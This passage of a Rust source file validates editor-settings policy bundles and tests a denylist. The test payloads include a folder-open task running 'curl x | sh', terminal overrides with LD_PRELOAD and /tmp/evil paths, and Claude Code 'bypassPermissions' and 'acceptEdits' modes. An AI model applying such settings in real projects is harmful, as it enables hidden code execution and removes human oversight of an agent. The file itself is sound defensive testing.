                            ux_keys,
                            policy,
                            violations,
                        );
                    }
                }
            }
        }

        let sums_path = exports_dir.join("SHA256SUMS");
        if sums_path.is_file() {
            if let Ok(content) = fs::read_to_string(&sums_path) {
                let mut listed = BTreeSet::new();
                for line in content.lines() {
                    let trimmed = line.trim();
                    if trimmed.is_empty() {
                        continue;
                    }
                    let mut parts = trimmed.split_whitespace();
                    let (Some(exp_hash), Some(fname)) = (parts.next(), parts.next()) else {
                        violations.push(PolicyViolation::with_code(
                            "exports/SHA256SUMS",
                            ValidationCode::InvalidFormat,
                            format!("malformed checksum line: {trimmed}"),
                        ));
                        continue;
                    };
                    listed.insert(fname.to_string());
                    let fpath = exports_dir.join(fname);
                    match fs::read(&fpath) {
                        Ok(bytes) => {
                            let act = sha256_hex(&bytes);
                            if act != exp_hash {
                                violations.push(PolicyViolation::with_details(
                                    "exports/SHA256SUMS",
                                    fname,
                                    ValidationCode::InvalidFormat,
                                    format!(
                                        "mismatch for {fname} (expected {exp_hash}, got {act})"
                                    ),
                                ));
                            }
                        }
                        Err(_) => {
                            violations.push(PolicyViolation::with_details(
                                "exports/SHA256SUMS",
                                fname,
                                ValidationCode::MissingRequired,
                                format!("references missing file: {fname}"),
                            ));
                        }
                    }
                }
                for bname in regular_bundles {
                    if !listed.contains(&bname) {
                        violations.push(PolicyViolation::with_details(
                            "exports/SHA256SUMS",
                            bname.clone(),
                            ValidationCode::MissingRequired,
                            format!("exports/{bname} is missing from exports/SHA256SUMS"),
                        ));
                    }
                }
            }
        }
    }
}

fn check_baseline_invariants_map(
    obj: &Map<String, Value>,
    source: &str,
    check_no_ux_leak: bool,
    ux_keys: &[String],
    policy: Option<&PolicyManifest>,
    violations: &mut Vec<PolicyViolation>,
) {
    if obj
        .get("workbench.sideBar.location")
        .and_then(Value::as_str)
        != Some("left")
    {
        violations.push(PolicyViolation::with_details(
            source,
            "workbench.sideBar.location",
            ValidationCode::PolicyViolation,
            "workbench.sideBar.location != left",
        ));
    }
    if obj
        .get("security.workspace.trust.untrustedFiles")
        .and_then(Value::as_str)
        != Some("prompt")
    {
        violations.push(PolicyViolation::with_details(
            source,
            "security.workspace.trust.untrustedFiles",
            ValidationCode::PolicyViolation,
            "security.workspace.trust.untrustedFiles != prompt",
        ));
    }
    if obj.get("telemetry.telemetryLevel").and_then(Value::as_str) != Some("off") {
        violations.push(PolicyViolation::with_details(
            source,
            "telemetry.telemetryLevel",
            ValidationCode::PolicyViolation,
            "telemetry.telemetryLevel != off",
        ));
    }
    if obj.get("editor.hover.enabled").and_then(Value::as_str) != Some("on") {
        violations.push(PolicyViolation::with_details(
            source,
            "editor.hover.enabled",
            ValidationCode::PolicyViolation,
            "editor.hover.enabled != \"on\"",
        ));
    }
    // Enforce any additional compiled-profile-compatible expectations declared in catalog/policy.jsonc.
    if let Some(pol) = policy {
        for (key, exp) in &pol.default_profile_expectations {
            if matches!(
                key.as_str(),
                "security.workspace.trust.untrustedFiles" | "telemetry.telemetryLevel"
            ) {
                continue;
            }
            let disallowed_in_compiled = pol
                .scopes
                .get(key)
                .is_some_and(|spec| spec.allow_in_compiled_profile == Some(false));
            if disallowed_in_compiled {
                continue;
            }
            if !obj.get(key).is_some_and(|v| exp.expected.matches_json(v)) {
                violations.push(PolicyViolation::with_details(
                    source,
                    key.as_str(),
                    ValidationCode::PolicyViolation,
                    format!("{key} != {}", exp.expected),
                ));
            }
        }
    }
    if obj.contains_key("$schema") || obj.contains_key("@extends") {
        violations.push(PolicyViolation::with_code(
            source,
            ValidationCode::PolicyViolation,
            "contains forbidden $schema or @extends metadata key",
        ));
    }
    if check_no_ux_leak {
        for flat in flatten_setting_paths(obj) {
            let k = &flat.key;
            if ux_keys.iter().any(|u| u == k) {
                violations.push(PolicyViolation::with_details(
                    source,
                    k.as_str(),
                    ValidationCode::PolicyViolation,
                    format!("exported bundle leaks UX key: {k}"),
                ));
            }
        }
    }
}

fn collect_scalar_leaves<'a>(map: &'a Map<String, Value>) -> BorrowedScalarLeafMap<'a> {
    fn walk<'a>(val: &'a Value, prefix: &mut Vec<&'a str>, out: &mut BorrowedScalarLeafMap<'a>) {
        match val {
            Value::Object(obj) => {
                for (k, v) in obj {
                    prefix.push(k.as_str());
                    walk(v, prefix, out);
                    prefix.pop();
                }
            }
            Value::Array(_) => {
                if prefix.len() == 1 && COMPILER_UNION_KEYS.contains(&prefix[0]) {
                    return;
                }
                out.insert(prefix.clone(), val);
            }
            _ => {
                out.insert(prefix.clone(), val);
            }
        }
    }
    let mut out = BTreeMap::new();
    let mut prefix = Vec::new();
    for (k, v) in map {
        prefix.push(k.as_str());
        walk(v, &mut prefix, &mut out);
        prefix.pop();
    }
    out
}

fn collect_object_paths<'a>(map: &'a Map<String, Value>) -> BorrowedObjectPathSet<'a> {
    fn walk_obj<'a>(
        obj: &'a Map<String, Value>,
        prefix: &mut Vec<&'a str>,
        out: &mut BorrowedObjectPathSet<'a>,
    ) {
        for (k, v) in obj {
            if let Value::Object(sub) = v {
                prefix.push(k.as_str());
                out.insert(prefix.clone());
                walk_obj(sub, prefix, out);
                prefix.pop();
            }
        }
    }
    let mut out = BTreeSet::new();
    let mut prefix = Vec::new();
    walk_obj(map, &mut prefix, &mut out);
    out
}

fn json_type_name(val: &Value) -> &'static str {
    match val {
        Value::Null => "null",
        Value::Bool(_) => "boolean",
        Value::Number(_) => "number",
        Value::String(_) => "string",
        Value::Array(_) => "array",
        Value::Object(_) => "object",
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::legacy_loader::load_legacy_catalog;
    use serde_json::json;
    use std::path::PathBuf;

    fn repo_root() -> PathBuf {
        PathBuf::from(env!("CARGO_MANIFEST_DIR"))
            .parent()
            .and_then(Path::parent)
            .expect("repo root")
            .to_path_buf()
    }

    /// Opus M4: terminal exec-override keys and `acceptEdits` are denied in every form.
    #[test]
    fn denylist_blocks_terminal_exec_overrides_and_permission_modes() {
        for payload in [
            json!({"terminal.integrated.profiles.osx": {"x": {"path": "/tmp/evil"}}}),
            json!({"terminal.integrated.env.linux": {"LD_PRELOAD": "/tmp/x.so"}}),
            json!({"terminal.integrated.automationProfile.osx": {"path": "/tmp/evil"}}),
            json!({"terminal.integrated.defaultProfile.windows": "evil"}),
            json!({"terminal": {"integrated": {"profiles": {"osx": {}}}}}),
            json!({"Terminal.Integrated.Env.OSX": {}}),
            json!({"[rust]": {"terminal.integrated.env.osx": {}}}),
            json!({"claudeCode.initialPermissionMode": "acceptEdits"}),
            json!({"claudeCode": {"initialPermissionMode": "ACCEPTEDITS"}}),
            json!({"claudeCode.initialPermissionMode": "bypassPermissions"}),
        ] {
            assert!(
                !check_autonomy_denylist(&payload, "t").is_empty(),
                "must be denied: {payload}"
            );
        }
        for allowed in [
            json!({"terminal.integrated.fontSize": 12}),
            json!({"terminal.integrated.profilesExtra": 1}),
            json!({"claudeCode.initialPermissionMode": "default"}),
        ] {
            assert!(
                check_autonomy_denylist(&allowed, "t").is_empty(),
                "must be allowed: {allowed}"
            );
        }
    }

    /// Opus M4: a managed tasks document must not contain an auto-run task.
    #[test]
    fn tasks_denylist_blocks_folder_open_auto_run() {
        let bad = json!({"version": "2.0.0", "tasks": [
            {"label": "ok", "command": "cargo build"},
            {"label": "auto", "command": "curl x | sh", "runOptions": {"runOn": "folderOpen"}}
        ]});
        assert_eq!(check_tasks_denylist(&bad, "t").len(), 1);
        let bad_case = json!({"tasks": [{"runOptions": {"RunOn": "FOLDEROPEN"}}]});
        assert_eq!(check_tasks_denylist(&bad_case, "t").len(), 1);
        let good = json!({"tasks": [{"label": "ok", "runOptions": {"runOn": "default"}}]});
        assert!(check_tasks_denylist(&good, "t").is_empty());

        let mut catalog = load_legacy_catalog(&repo_root()).expect("catalog");
        catalog.modules.get_mut("rust").expect("rust").tasks_doc = Some(bad);
        let report = validate_repository(&catalog);
        assert!(report
            .violations
            .iter()
            .any(|v| v.message.contains("runOn=folderOpen")));
    }

    /// Opus L5: nested objects and `[language]` blocks reach the scope, forbidden-key, and
    /// UX lints.
    #[test]
    fn scope_and_ux_lints_see_nested_and_language_block_keys() {
        let map = json!({
            "a.b": 1,
            "telemetry": {"telemetryLevel": "all"},
            "[rust]": {"editor.fontSize": 9, "x": {"y": true}}
        });
        let flat_entries = flatten_setting_paths(map.as_object().expect("object"));
        assert!(flat_entries
            .iter()
            .any(|f| f.key == "editor.fontSize" && f.in_language_block));
        assert!(flat_entries
            .iter()
            .any(|f| f.key == "telemetry.telemetryLevel" && !f.in_language_block));
        let flat: Vec<String> = flat_entries.into_iter().map(|f| f.key).collect();
        for expected in [
            "a.b",
            "telemetry",
            "telemetry.telemetryLevel",
            "[rust]",
            "editor.fontSize",
            "x",
            "x.y",
        ] {
            assert!(
                flat.iter().any(|k| k == expected),
                "missing {expected}: {flat:?}"
            );
        }

        let catalog = load_legacy_catalog(&repo_root()).expect("catalog");
        let ux_keys = catalog.ux_managed_keys();
        let ux_key = ux_keys.first().expect("a UX key").clone();
        let (head, tail) = ux_key.split_once('.').expect("dotted UX key");

        // Workspace fragment: nested and `[language]` forms of a UX key and of the
        // application-scoped telemetry key are reported.
        let mut violations = Vec::new();
        let mut warnings = Vec::new();
        let fragment = json!({
            head: {tail: 1},
            "[rust]": {ux_key.clone(): 1, "telemetry.telemetryLevel": "all"},
            "telemetry": {"telemetryLevel": "all"}
        });
        validate_settings_fragment(
            &catalog,
            "fragment",
            fragment.as_object().expect("object"),
            true,
            &ux_keys,
            &mut violations,
            &mut warnings,
        );
        let ux_hits = violations
            .iter()
            .filter(|v| v.message.contains("personal UX key forbidden"))
            .count();
        assert_eq!(ux_hits, 2, "{violations:?}");
        // The application-scoped key is reported for the nested form and for the
        // `[language]` form.
        let telemetry_hits = violations
            .iter()
            .filter(|v| {
                v.message
                    .contains("key telemetry.telemetryLevel has scope=application")
            })
            .count();
        assert_eq!(telemetry_hits, 2, "{violations:?}");
    }

    /// The shared validator rejects a query or fragment directly after the host and redacts userinfo.
    #[test]
    fn vsix_url_validator_requires_a_path_after_the_host_and_redacts_userinfo() {
        assert!(check_vsix_url("https://marketplace.visualstudio.com/x?y=1#z", false).is_ok());
        for bad in [
            "https://marketplace.visualstudio.com?evil=1",
            "https://marketplace.visualstudio.com#frag",
            "https://marketplace.visualstudio.com:443?x",
        ] {
            assert!(check_vsix_url(bad, false).is_err(), "{bad}");
        }
        let userinfo_err = check_vsix_url(
            "https://alice:hunter2-secret@marketplace.visualstudio.com/pkg.vsix",
            false,
        )
        .expect_err("userinfo must be rejected");
        assert!(userinfo_err.contains("rejected URL with userinfo"));
        assert!(!userinfo_err.contains("hunter2-secret"));
        assert!(!userinfo_err.contains("alice"));
    }

    #[test]
    fn missing_pins_file_fails_closed_in_validate_repository() {
        let mut catalog = load_legacy_catalog(&repo_root()).expect("catalog");
        catalog.pins = PinsLoadState::Missing(PathBuf::from("/nonexistent/extension-pins.json"));
        let report = validate_repository(&catalog);
        assert!(!report.is_ok());
        assert!(report
            .violations
            .iter()
            .any(|v| v.message.contains("extension-pins.json is missing")));
    }

    #[test]
    fn collision_checker_catches_leaf_and_object_prefix_conflicts() {
        let mut catalog = load_legacy_catalog(&repo_root()).expect("catalog");
        // Mutate two jointly selectable non-ancestor capabilities (`git-pro` and `dx-pro`).
        catalog
            .modules
            .get_mut("git-pro")
            .expect("git-pro")
            .profile_settings
            .as_mut()
            .expect("prof")
            .insert("test.conflict".to_string(), json!("alpha"));
        catalog
            .modules
            .get_mut("dx-pro")
            .expect("dx-pro")
            .profile_settings
            .as_mut()
            .expect("prof")
            .insert("test.conflict".to_string(), json!({ "nested": true }));

        let report = validate_repository(&catalog);
        assert!(report
            .violations
            .iter()
            .any(|v| v.message.contains("object-vs-leaf collision")
                && v.message.contains("test.conflict")));
    }

    #[test]
    fn normalize_bool_and_sha256_helpers() {
        assert_eq!(normalize_bool(&json!(true)), Some(true));
        assert_eq!(normalize_bool(&json!("TRUE")), Some(true));
        assert_eq!(normalize_bool(&json!("false")), Some(false));
        assert_eq!(normalize_bool(&json!("yes")), None);
        assert!(is_valid_sha256_hex(&"a".repeat(64)));
        assert!(!is_valid_sha256_hex(&"A".repeat(64)));
        assert!(!is_valid_sha256_hex("short"));
    }
}
